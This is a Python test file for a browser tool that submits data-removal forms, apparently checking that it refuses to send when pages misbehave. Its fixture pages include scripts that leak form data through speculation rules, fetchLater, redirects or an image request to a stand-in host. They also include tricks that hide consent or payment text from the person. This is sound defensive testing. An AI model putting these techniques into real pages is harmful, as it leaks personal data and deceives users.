"""Near misses of the third review's attacks (`test_attack3_*.py`): what may go with a form, what
counts as sent, and what the person is shown. Real browser, made-up pages on this computer."""

import time
from dataclasses import replace

import pytest

from stealth.cases.state import get_case
from stealth.core.errors import StealthError
from stealth.forms import flow
from stealth.forms import window as windows
from stealth.forms.plan import Seen, extras, unwanted
from stealth.forms.window import FormWindow, difference
from stealth.inbox import verify
from tests.forms_helpers import THANKS, Server, prepared, removal, sent
from tests.test_attack3_answers import POST, go, setup, site, window  # noqa: F401
from tests.test_forms_gate import connect, internet, world  # noqa: F401

pytestmark = pytest.mark.usefixtures("held_back_features_on")


@pytest.fixture(autouse=True)
def _no_long_waits(monkeypatch):
    monkeypatch.setattr(windows, "ANSWER", 6.0)


def listed(item):
    return [words for key, words in item.plan.typed if key == "hidden"]


def in_page(window, script):  # noqa: F811
    window._call(lambda: window._page.evaluate(f"()=>{{{script}}}"))


def maybe(profile, item):
    return flow.may_have_gone(profile, get_case(profile.conn, item.case.id))


# What counts as sent ------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("code", "to", "after", "is_sent"),
    [
        (303, "/thanks", 200, True),
        (303, "/thanks", 500, False),  # the page it led to failed
        (303, "/thanks?email=test.person%40example.org", 200, False),  # details in an address
        (303, "https://127.0.0.1:1/thanks", 200, False),
    ],
)
def test_where_the_answer_leads(profile, site, setup, window, code, to, after, is_sent):  # noqa: F811
    site.pages["/"] = removal()
    site.answer = lambda h: h.head(code, Location=to)
    site.pages["/thanks"] = THANKS
    if after != 200:
        site.redirects["/thanks"] = (after, "/")
    item, out = go(profile, setup, window)
    assert out.sent is is_sent and maybe(profile, item) is not is_sent
    assert not [h for h in site.seen_details() if h[0] == "GET"]


def test_a_page_that_goes_to_its_thanks_by_itself(profile, site, setup, window):  # noqa: F811
    """The form arrived, but where a script goes next could carry anything: the person is asked."""
    site.pages["/"] = removal(
        more=f"<script>f.onsubmit=e=>{{e.preventDefault();{POST}"
        ".then(()=>{location='/thanks'})}</script>"
    )
    site.pages["/thanks"] = THANKS
    item, out = go(profile, setup, window)
    assert not out.sent and maybe(profile, item) and len(site.posts) == 1
    assert "/thanks" not in [path for _, path, _ in site.hits]


def test_the_window_is_closed_once_the_answer_is_read(profile, site, setup, window):  # noqa: F811
    site.pages["/"] = removal()
    _, out = go(profile, setup, window)
    assert out.sent and window._context is None and not window._gate._thread.is_alive()


# What goes with it ------------------------------------------------------------------------


def test_what_was_already_set_is_shown(profile, site, setup, window):  # noqa: F811
    site.pages["/"] = removal(
        "<input type=hidden name=csrf_token value=a8f3e1><input type=hidden name=source value=web>"
        "<input type=hidden name=email value=other@example.net><input type=hidden name=blank>",
        action="/submit?ref=menu",
        button="<button name=go value=1>Submit request</button>",
    )
    item, out = go(profile, setup, window)
    assert listed(item) == ["source: web", "email: other@example.net", "go: 1", "ref: menu"]
    assert out.sent


SEEN = Seen("https://a.example/", "https://a.example/send", "post", [], {})


@pytest.mark.parametrize(
    ("pair", "blocked"),
    [
        (("_token", "aGVsbG8="), False),
        (("form_id", "contact_7"), False),
        (("request_type", "deletion"), False),
        (("request_type", "correction"), True),
        (("csrf_token", "newsletter yes"), True),
        (("form_id", "newsletter-signup"), True),
        (("contact_ok", "1"), True),
        (("blob", "x" * 400), True),  # too long to show anybody
        (("odd", "a\u202eb"), True),  # and what can't be shown
    ],
)
def test_a_value_nobody_typed(pair, blocked):
    assert bool(unwanted(replace(SEEN, sends=(pair,)))) is blocked


def test_only_harmless_kinds_pass_without_being_shown():
    silent = [("_token", "a"), ("__RequestVerificationToken", "b-_1"), ("x", "")]
    silent.append(("g-recaptcha-response", "abc"))
    shown = [("token", "yes please"), ("tokens", "1"), ("my-recaptcha-response", "x")]
    assert extras(replace(SEEN, sends=(*silent, *shown))) == shown
    twice = [("email", "a"), ("email", "a")]  # one typed, and one that was there already
    assert extras(replace(SEEN, sends=tuple(twice)), [("email", "a")]) == twice[:1]


@pytest.mark.parametrize("path", ["/newsletter/send", "/subscribe", "/terms/accept"])
def test_an_address_that_agrees_to_something(path):
    assert unwanted(replace(SEEN, action=f"https://a.example{path}"))
    assert not unwanted(replace(SEEN, action="https://a.example/unsubscribe"))


HEADERS = {
    "X-Requested-With": ("XMLHttpRequest", True),
    "X-CSRF-Token": ("abc", True),
    "X-XSRF-TOKEN": ("abc", True),
    "X-Consent": ("yes", False),
    "Authorization": ("yes", False),
}


@pytest.mark.parametrize("name", HEADERS)
def test_headers_a_page_adds(profile, site, setup, window, name):  # noqa: F811
    value, goes = HEADERS[name]
    site.pages["/"] = removal(
        more="<p id=out></p><script>f.onsubmit=e=>{e.preventDefault();fetch('/submit',"
        f"{{method:'POST',headers:{{'{name}':'{value}'}},"
        "body:new URLSearchParams(new FormData(f))})"
        ".then(r=>r.text()).then(t=>out.textContent=t)}</script>"
    )
    item, out = go(profile, setup, window)
    assert out.sent is goes and len(site.posts) == int(goes)
    if not goes:
        assert "Nothing was sent." in out.reason and not maybe(profile, item)


def test_only_a_robot_checks_exact_answer_is_left_out():
    agreed = (("email", "a"),)
    for name in ("g-recaptcha-response", "h-captcha-response", "cf-turnstile-response"):
        assert not difference(agreed, [*agreed, (name, "x")], robot=True)
    for name in ("newsletter_captcha", "g-recaptcha-response-2", "turnstile"):
        assert difference(agreed, [*agreed, (name, "x")], robot=True)


# Words, wherever they are ------------------------------------------------------------------------

AGREE = "By submitting you agree to receive marketing emails."
HIDDEN = {
    "in a closed part": removal(
        "<p id=n></p>",
        more=f"<script>n.attachShadow({{mode:'closed'}}).innerHTML='{AGREE}'</script>",
    ),
    "with letters that aren't drawn": removal(AGREE.replace("market", "mar\u200bket")),
    "in two paragraphs": removal("<p>By submitting you agree</p><p>to receive offers.</p>"),
    "as a list's marker": removal(f"<ul style='list-style-type:\"{AGREE}\"'><li>Hello</ul>"),
    "with no box of its own": removal(f"<p style='display:contents'>{AGREE}</p>"),
    "far below": removal(more=f"<h2>News</h2><div style='height:3000px'></div><footer>{AGREE}"),
    "in a frame": removal(more=f'<iframe srcdoc="{AGREE}"></iframe>'),
    "about sharing": removal(more="<p>You consent to us sharing this with our affiliates.</p>"),
    "a signature": removal(more="<p>Your typed name counts as your signature.</p>"),
    "an account": removal(more="<p>When you press send we will set up an account for you.</p>"),
    "a payment": removal(more="<p>By clicking submit you agree to pay a \u00a35 fee.</p>"),
}


@pytest.mark.parametrize("name", HIDDEN)
def test_agreeing_by_sending_is_the_persons(profile, site, setup, window, name):  # noqa: F811
    site.pages["/"] = HIDDEN[name]
    item, _ = go(profile, setup, window)
    assert item.plan.blockers and not item.plan.values and not site.posts


def test_ordinary_words_round_a_form_are_no_reason_to_stop(profile, site, setup, window):  # noqa: F811
    site.pages["/"] = removal(
        "<p>By submitting this form you confirm you have read our privacy notice.</p>",
        more="<p>We will reply within a month.</p><h2>More</h2><nav>Create an account</nav>"
        "<footer>Our newsletter. Marketing preferences. Payment terms. Digital signage.</footer>",
    )
    item, out = go(profile, setup, window)
    assert not item.plan.blockers and out.sent


# The picture, and what is under it ---------------------------------------------------------------

SMALL = "<p id=p>We share these details with data brokers.</p>"
COVERS = {
    "covered": "const r=p.getBoundingClientRect(),c=document.createElement('div');"
    "c.style.cssText=`position:absolute;background:#fff;left:0;top:${r.top+scrollY}px;"
    "width:900px;height:${r.height}px`;document.body.append(c)",
    "covered by something the mouse goes through": "const r=p.getBoundingClientRect(),"
    "c=document.createElement('div');c.style.cssText=`position:absolute;pointer-events:none;"
    "background:#fff;left:0;top:${r.top+scrollY}px;width:900px;height:${r.height}px`;"
    "document.body.append(c)",
    "moved away": "p.style.cssText='position:absolute;left:-9999px'",
    "white on white": "p.style.color='#fff'",
    "hidden": "p.hidden=true",
}


@pytest.mark.parametrize("name", COVERS)
def test_words_that_go_after_the_picture(profile, site, setup, window, name):  # noqa: F811
    site.pages["/"] = removal(SMALL)
    item = prepared(profile, setup[0], window, setup[1])
    assert not item.plan.blockers
    in_page(window, COVERS[name])
    out = sent(profile, item, window)
    assert not out.sent and not site.posts and "Nothing was sent." in out.reason


def test_words_hidden_only_while_the_picture_is_taken(profile, site, setup, window):  # noqa: F811
    """A picture of the whole page needs a taller window, which a style can tell."""
    site.pages["/"] = removal(
        SMALL,
        more="<style>@media(min-height:1500px){#p{color:#fff}}</style>"
        "<div style='height:3000px'></div>",
    )
    item = prepared(profile, setup[0], window, setup[1])
    assert item.plan.blockers and not item.picture
    assert not sent(profile, item, window).sent and not site.posts


def test_something_moving_elsewhere_on_the_page_changes_nothing(
    profile,
    site,  # noqa: F811
    setup,  # noqa: F811
    window,  # noqa: F811
):
    site.pages["/"] = removal(
        SMALL,
        more="<h2 style='margin-top:900px'>Today</h2><p id=t></p><script>"
        "setInterval(()=>t.textContent=Date.now(),50)</script>",
    )
    item = prepared(profile, setup[0], window, setup[1])
    assert item.picture.startswith(b"\x89PNG") and window._page.viewport_size
    size = window._call(lambda: window._page.evaluate("()=>[innerWidth,innerHeight]"))
    assert size == [1280, 720]  # as it was before the picture
    assert sent(profile, item, window).sent


# Ways out ------------------------------------------------------------------------


def test_only_sites_named_beforehand_after_send(world):  # noqa: F811
    (profile, case, window, brokers), site, _, _ = world  # noqa: F811
    site.pages["/"] = removal()
    prepared(profile, case, window, brokers)
    assert window._hosts == {"www.orbit.example"}


def test_a_worker_that_was_there_already(profile, site, setup, window):  # noqa: F811
    site.pages["/w.js"] = "onmessage=()=>0"
    site.pages["/"] = removal(more="<script>window.w=new Worker('/w.js')</script>")
    item, out = go(profile, setup, window)
    assert not out.sent and not site.posts
    assert "Nothing was sent." in out.reason and not maybe(profile, item)


@pytest.mark.parametrize(
    ("name", "counts"),
    [
        ("x-test-person.thirdparty.example", True),
        ("x.www.orbit.example", True),
        ("edge.microsoft.com", False),  # the browser's own, whatever page is open
        ("edge.microsoft.com.thirdparty.example", True),
        ("notmicrosoft.com", True),
    ],
)
def test_a_try_to_reach_anywhere_is_not_nothing(world, internet, monkeypatch, name, counts):  # noqa: F811
    """The gate refuses it without even looking the name up, but Stealth no longer says for
    certain that nothing left."""
    (profile, case, window, brokers), site, other, _ = world  # noqa: F811
    site.pages["/"] = removal(more="<script>f.onsubmit=()=>false</script>")
    real, looked = window._open_for_one, []

    def and_try():
        real()
        monkeypatch.setattr(verify, "_resolve", lambda host: looked.append(host) or [])
        sock, line = connect(window._gate, f"{name}:443")
        sock.close()
        assert " 200 " not in line

    monkeypatch.setattr(window, "_open_for_one", and_try)
    item = prepared(profile, case, window, brokers)
    assert not sent(profile, item, window).sent
    assert not looked and not other.hits and not site.posts
    assert maybe(profile, item) is counts


@pytest.mark.parametrize("off", [False, True], ids=["control", "as shipped"])
def test_reports_the_browser_sends_by_itself_do_not_leave(internet, tmp_path, monkeypatch, off):  # noqa: F811
    """A site can ask for reports of what its own rules block. The browser sends those by itself
    some seconds later, past the window's own check, with the whole blocked address in them."""
    if not off:
        args = [a for a in FormWindow.ARGS if not a.startswith("--disable-features")]
        monkeypatch.setattr(FormWindow, "ARGS", args)

    class Trusting(FormWindow):  # these reports go only to a site with a certificate it trusts
        LAUNCH = {**FormWindow.LAUNCH, "args": ["--ignore-certificate-errors"]}  # noqa: RUF012

    def serve(h):
        h.head(
            **{
                "Content-Security-Policy": "img-src 'self'; report-to all",
                "Reporting-Endpoints": 'all="https://www.orbit.example/reports"',
            }
        )
        h.wfile.write(b"<script>new Image().src='https://no.example/?email=a'</script><form>")

    with Server() as company:
        internet[1]["www.orbit.example"] = company.tls(tmp_path).port
        company.serve = {"/": serve}
        window = Trusting(headless=True)
        window.domains = {"orbit.example"}
        try:
            window.open("https://www.orbit.example/")
            until = time.monotonic() + (25 if off else 80)
            while time.monotonic() < until and "/reports" not in [p for _, p, _ in company.hits]:
                window._call(lambda: window._page.wait_for_timeout(500))
        finally:
            window.close()
        assert ("/reports" in [p for _, p, _ in company.hits]) is not off


# Time and size ------------------------------------------------------------------------


@pytest.mark.parametrize(("size", "read"), [(300 * 1024, False), (900, True)])
def test_a_value_far_too_big_is_not_read(profile, site, setup, window, size, read):  # noqa: F811
    site.pages["/"] = removal(
        "<input type=hidden name=token id=t>", more=f"<script>t.value='a'.repeat({size})</script>"
    )
    item = prepared(profile, setup[0], window, setup[1])
    assert bool(item.plan.values) is read
    assert read or "far bigger" in item.plan.blockers[0]


def test_deciding_has_the_same_time_limit_as_the_page(monkeypatch):
    monkeypatch.setattr(windows, "WAIT", 0.3)
    window = FormWindow()  # noqa: F811
    try:
        start = time.monotonic()
        with pytest.raises(StealthError):
            window.within(lambda: time.sleep(3))
        assert time.monotonic() - start < 2
    finally:
        window.close()


def test_a_server_that_never_answers_may_have_it(profile, setup, window, site):  # noqa: F811
    site.slow = {"/submit": 30}
    site.pages["/"] = removal(
        more=f"<p id=out></p><script>f.onsubmit=e=>{{e.preventDefault();{POST};"
        f"out.textContent='{THANKS}'}}</script>"
    )
    item, out = go(profile, setup, window)
    assert not out.sent and "stopped answering" in out.reason and maybe(profile, item)
    assert isinstance(site, Server) and profile.settings().forms_approved == 0


QUIET_WAYS = {
    "prefetch rules": "const s=document.createElement('script');s.type='speculationrules';"
    "s.textContent=JSON.stringify({KIND:[{source:'list',eagerness:'immediate',"
    "urls:['/later?'+new URLSearchParams(new FormData(f))]}]});document.head.append(s)",
    "a deferred fetch": "fetchLater('/later?'+new URLSearchParams(new FormData(f)),"
    "{activateAfter:0})",
}


@pytest.mark.parametrize(
    "way",
    [
        QUIET_WAYS["prefetch rules"].replace("KIND", "prefetch"),
        QUIET_WAYS["prefetch rules"].replace("KIND", "prerender"),
        QUIET_WAYS["a deferred fetch"],
    ],
    ids=["prefetch", "prerender", "deferred"],
)
@pytest.mark.parametrize("when", ["instead", "as well"])
def test_what_a_browser_fetches_for_later_does_not_leave(
    profile,
    site,  # noqa: F811
    setup,  # noqa: F811
    window,  # noqa: F811
    way,
    when,
):
    stop = "e.preventDefault();" if when == "instead" else ""
    site.pages["/"] = removal(
        more=f"<script>f.addEventListener('submit',e=>{{{stop}{way}}})</script>"
    )
    site.answer = lambda h: (time.sleep(2), h.html(THANKS))
    _, out = go(profile, setup, window)
    again = [h for h in site.seen_details() if h[0] == "GET"]
    assert not again and out.sent is (when == "as well")
